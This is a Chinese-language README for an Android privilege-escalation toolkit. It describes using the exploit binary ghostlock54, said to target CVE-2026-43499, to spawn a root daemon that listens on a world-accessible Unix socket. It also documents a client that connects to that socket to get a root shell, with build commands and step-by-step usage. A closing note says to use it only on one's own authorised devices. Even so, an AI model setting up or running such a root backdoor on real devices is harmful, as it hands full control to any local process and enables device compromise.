# su — Unix-socket root 通道

一套 Android 上的临时 root 通道：exploit 提权后以 root 身份常驻一个 Unix domain socket 守护进程 `sud`，任意 shell 通过客户端 `su` 连上去即可获得 root。

## 原理

1. `ghostlock54 -s /data/local/tmp/sud` 利用 CVE-2026-43499 提权；`-s [PROGRAM]` 会让提权后的 root 子进程直接 `execl` 指定程序。
2. `sud` 以 root 运行，`bind` Unix socket `/data/local/tmp/.sud.sock`，`accept` 后 `fork`，把 socket dup 到 0/1/2，再 `exec /system/bin/sh`。
3. `su` 客户端连接该 socket，双向转发 stdin/stdout；`su -c "cmd"` 发一行命令后退出。
4. ghostlock54 父进程保活，防止内核 PI 悬挂指针触发 panic。

## 编译

需要 aarch64 musl 交叉编译器（静态链接，避免依赖 bionic）：

```sh
cd su && make
# 或：aarch64-linux-musl-gcc -O2 -static -o sud sud.c
#     aarch64-linux-musl-gcc -O2 -static -o su  su.c
```

## 用法

先把 `su`/`sud` 放进 `/data/local/tmp/` 并 `chmod 755`。**每次开机只能启动一次**（exploit 会留内核 PI 残留，重复运行会 panic）。

```sh
# 1) 干净开机后，提权并启动 root 守护进程（输出重定向避免 SIGPIPE）
/data/local/tmp/ghostlock54 -s /data/local/tmp/sud > /data/local/tmp/sud.log 2>&1 &
# 2) 确认 socket 生成
ls -l /data/local/tmp/.sud.sock
# 3) 拿 root
/data/local/tmp/su -c id
# => uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
```

## 安全提示

- 该 su 是**临时**的：重启后失效。
- socket 权限为 0777，任何本地进程都能连上获得 root —— 仅限自有设备、调试时使用。
- 只在明确授权的设备上使用。
